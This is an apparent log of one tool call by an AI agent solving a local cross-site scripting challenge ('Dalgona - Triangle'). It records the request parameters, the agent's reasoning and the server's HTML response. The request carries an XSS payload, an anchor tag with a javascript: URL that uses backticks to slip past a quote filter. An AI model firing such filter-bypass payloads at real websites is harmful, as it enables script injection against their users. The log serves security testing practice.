# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: probe_js_protocol_no_quotes
- **Call ID**: 3IdYMQdPnwX5owGLGkIhJXUYNy5

## Parameters

Parameter generation took **6.73s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_js_protocol_no_quotes",
  "params": {
    "url": "http://127.0.0.1:32786/page",
    "method": "GET",
    "query-params": "name=<a href=javascript:alert`XSS`>",
    "timeout": 10,
    "redirect-times": 0,
    "show-request": "no"
  },
  "call_expectations": "~3s, success when response shows whether javascript: protocol is filtered or reflected; using backtick instead of single quotes since ' is confirmed filtered"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: name=<a href=javascript:alert`XSS`>
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:32786/page
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32786/page)
[info] request packet (222 bytes):
GET /page?name=%3Ca+href%3Djavascript%3Aalert%60XSS%60%3E HTTP/1.1
Host: 127.0.0.1:32786
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:32786 is open
[info] dns: 190ns, connect: 224.878µs, server: 3.794007ms, total: 4.70501ms
[info] response: HTTP/1.0 200 OK (body size: 815)
[info] response packet [size:970] saved to /home/djx/yakit-projects/temp/http-response-2175094269.txt
[info] response packet (970 bytes):
HTTP/1.0 200 OK
Content-Type: text/html; charset=utf-8
Server: Werkzeug/1.0.1 Python/2.7.18
Date: Thu, 03 Dec 2026 13:17:57 GMT
Content-Length: 815


    <html>
        <head>
            <link rel="shortcut icon" href="static/assets/fav-icon.png">
            <link rel="stylesheet" type="text/css" href="static/css/style.css">
            <link rel="stylesheet" type="text/css" href="static/css/xss/xss13.css">
            <title>Dalgona - Triangle</title>
        </head>

        <article class="widget widget__login">
        <div class="widget__content">
            <div class="box">
                <form class="box-form">
                    <img class="text-img" src="static/img/logo5_white.png">
                    <div class="solution-text">Sorry you can't use: 'script'</div>
                    
                    <input type=text name=name placeholder="Enter your name..." >>
                </form>
            </div>
        </div>
    </html>

``````````

## STDERR

(empty)
